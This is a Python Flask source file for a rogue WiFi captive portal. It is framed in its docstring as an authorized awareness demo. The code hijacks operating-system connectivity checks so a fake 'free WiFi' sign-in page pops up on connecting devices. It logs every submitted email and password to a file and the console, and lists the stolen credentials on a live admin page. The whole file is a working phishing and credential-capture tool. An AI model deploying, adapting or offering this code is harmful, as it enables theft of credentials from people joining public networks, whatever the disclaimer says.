#!/usr/bin/env python3
"""
portal.py - captive-portal web server for an AUTHORIZED WiFi awareness demo.

Serves a chosen HTML "free WiFi" sign-in template, answers OS captive-portal
detection so the page auto-opens on a connecting device, records whatever is
submitted, and shows it on a local /admin page.

AUTHORIZED, OWN-EQUIPMENT USE ONLY. See README.md. Keep portal templates
FICTIONAL - do not impersonate a real brand to capture real credentials.

Usage (normally launched by run.sh, which sets up the AP):
  sudo python3 portal.py --template riverside-cafe --ssid "Riverside Cafe Guest WiFi"
  # then browse http://<portal-ip>/admin  to view captures
"""
import argparse, datetime, json, os, threading
from pathlib import Path
from flask import (Flask, request, redirect, send_from_directory,
                   render_template_string, Response)

BASE = Path(__file__).resolve().parent
TEMPLATES_DIR = BASE / "templates"
CAPTURE_DIR = BASE / "captured"
CAPTURE_FILE = CAPTURE_DIR / "credentials.jsonl"

app = Flask(__name__)
_lock = threading.Lock()
_captures = []          # in-memory mirror for the /admin view
CONFIG = {"template": "riverside-cafe", "ssid": "Free WiFi"}


# ---- helpers ---------------------------------------------------------------

def template_path():
    return TEMPLATES_DIR / CONFIG["template"]


def record(fields):
    entry = {
        "time": datetime.datetime.now().isoformat(timespec="seconds"),
        "ip": request.remote_addr,
        "user_agent": request.headers.get("User-Agent", ""),
        "ssid": CONFIG["ssid"],
        "fields": fields,
    }
    with _lock:
        _captures.append(entry)
        CAPTURE_DIR.mkdir(exist_ok=True)
        with open(CAPTURE_FILE, "a") as fh:
            fh.write(json.dumps(entry) + "\n")
    # also print to the console running the server
    email = fields.get("email") or fields.get("username") or "?"
    pw = fields.get("password", "?")
    print(f"\n[CAPTURED] {entry['time']}  ip={entry['ip']}  "
          f"email={email!r}  password={pw!r}", flush=True)


def load_existing():
    if CAPTURE_FILE.exists():
        with open(CAPTURE_FILE) as fh:
            for line in fh:
                line = line.strip()
                if line:
                    try:
                        _captures.append(json.loads(line))
                    except json.JSONDecodeError:
                        pass


# ---- captive-portal detection endpoints ------------------------------------
# Return a redirect (not the "success" token the OS expects) so the device
# decides it is behind a captive portal and pops the sign-in page.

@app.route("/generate_204")
@app.route("/gen_204")
def android_check():
    return redirect("/", code=302)


@app.route("/hotspot-detect.html")
@app.route("/library/test/success.html")
def apple_check():
    return redirect("/", code=302)


@app.route("/ncsi.txt")
@app.route("/connecttest.txt")
def windows_check():
    return redirect("/", code=302)


# ---- the portal itself -----------------------------------------------------

@app.route("/")
def portal():
    return send_from_directory(template_path(), "index.html")


@app.route("/<path:asset>")
def portal_asset(asset):
    # serve css/images from the template folder; anything else -> portal
    f = template_path() / asset
    if f.is_file():
        return send_from_directory(template_path(), asset)
    return redirect("/", code=302)


@app.route("/login", methods=["POST", "GET"])
def login():
    if request.method == "POST":
        fields = {k: v for k, v in request.form.items()}
        record(fields)
    return render_template_string(SUCCESS_PAGE, ssid=CONFIG["ssid"])


# ---- admin: view captured credentials --------------------------------------

@app.route("/admin")
def admin():
    with _lock:
        rows = list(reversed(_captures))
    return render_template_string(ADMIN_PAGE, rows=rows, ssid=CONFIG["ssid"],
                                  count=len(rows))


@app.route("/admin/clear", methods=["POST"])
def admin_clear():
    with _lock:
        _captures.clear()
        if CAPTURE_FILE.exists():
            CAPTURE_FILE.unlink()
    return redirect("/admin", code=302)


SUCCESS_PAGE = """<!doctype html><meta name=viewport content="width=device-width,initial-scale=1">
<title>Connected</title>
<body style="font-family:-apple-system,Segoe UI,Roboto,sans-serif;background:#eef3f1;
 display:flex;min-height:100vh;align-items:center;justify-content:center;margin:0">
<div style="background:#fff;padding:32px 28px;border-radius:16px;text-align:center;
 box-shadow:0 10px 30px rgba(0,0,0,.08);max-width:340px">
 <div style="font-size:40px">&#9989;</div>
 <h2 style="margin:.4em 0;color:#1b2a27">You're connected</h2>
 <p style="color:#6b7a76;font-size:14px">Enjoy your WiFi at {{ ssid }}.</p>
</div></body>"""

ADMIN_PAGE = """<!doctype html><html><head><meta charset=utf-8>
<meta http-equiv="refresh" content="5">
<title>Captured - admin</title>
<style>
 body{font-family:-apple-system,Segoe UI,Roboto,monospace;background:#0f1412;color:#e6efec;margin:0;padding:24px}
 h1{font-size:18px;margin:0 0 4px}.sub{color:#7d938b;font-size:13px;margin:0 0 18px}
 table{border-collapse:collapse;width:100%;font-size:13px}
 th,td{border:1px solid #243029;padding:8px 10px;text-align:left;vertical-align:top}
 th{background:#17201c;color:#9fb3a8}
 tr:nth-child(even){background:#131a17}
 .creds{color:#7CFC9B}.muted{color:#6b7a76;font-size:11px}
 .bar{display:flex;justify-content:space-between;align-items:center;margin-bottom:14px}
 button{background:#7a1f1f;color:#fff;border:0;border-radius:8px;padding:8px 12px;cursor:pointer}
 code{background:#17201c;padding:1px 5px;border-radius:4px}
</style></head><body>
<div class=bar>
 <div><h1>Captured credentials &mdash; {{ ssid }}</h1>
 <p class=sub>{{ count }} entr{{ 'y' if count==1 else 'ies' }} &middot; auto-refresh 5s &middot; LOCAL admin view</p></div>
 <form method=post action=/admin/clear onsubmit="return confirm('Delete all captured entries?')">
  <button type=submit>Clear all</button></form>
</div>
{% if rows %}
<table><tr><th>Time</th><th>Client IP</th><th>Submitted fields</th><th>User-Agent</th></tr>
{% for r in rows %}
<tr><td>{{ r.time }}</td><td>{{ r.ip }}</td>
<td class=creds>{% for k,v in r.fields.items() %}<div><code>{{ k }}</code> = {{ v }}</div>{% endfor %}</td>
<td class=muted>{{ r.user_agent }}</td></tr>
{% endfor %}</table>
{% else %}<p class=sub>No captures yet. Waiting for submissions&hellip;</p>{% endif %}
</body></html>"""


def main():
    ap = argparse.ArgumentParser(description="captive-portal demo server (authorized use only)")
    ap.add_argument("-t", "--template", default="riverside-cafe",
                    help="folder under templates/ to serve as the portal")
    ap.add_argument("-s", "--ssid", default="Free WiFi", help="network name (for display/logs)")
    ap.add_argument("--host", default="0.0.0.0")
    ap.add_argument("--port", type=int, default=80)
    a = ap.parse_args()

    CONFIG["template"] = a.template
    CONFIG["ssid"] = a.ssid
    if not (template_path() / "index.html").is_file():
        avail = [p.name for p in TEMPLATES_DIR.iterdir() if p.is_dir()]
        raise SystemExit(f"template '{a.template}' has no index.html. "
                         f"available: {', '.join(avail) or '(none)'}")
    CAPTURE_DIR.mkdir(exist_ok=True)
    load_existing()
    print(f"[*] portal   : template={a.template!r}  ssid={a.ssid!r}")
    print(f"[*] serving  : http://{a.host}:{a.port}/")
    print(f"[*] admin    : http://{a.host}:{a.port}/admin   (view captures here)")
    app.run(host=a.host, port=a.port, threaded=True)


if __name__ == "__main__":
    main()
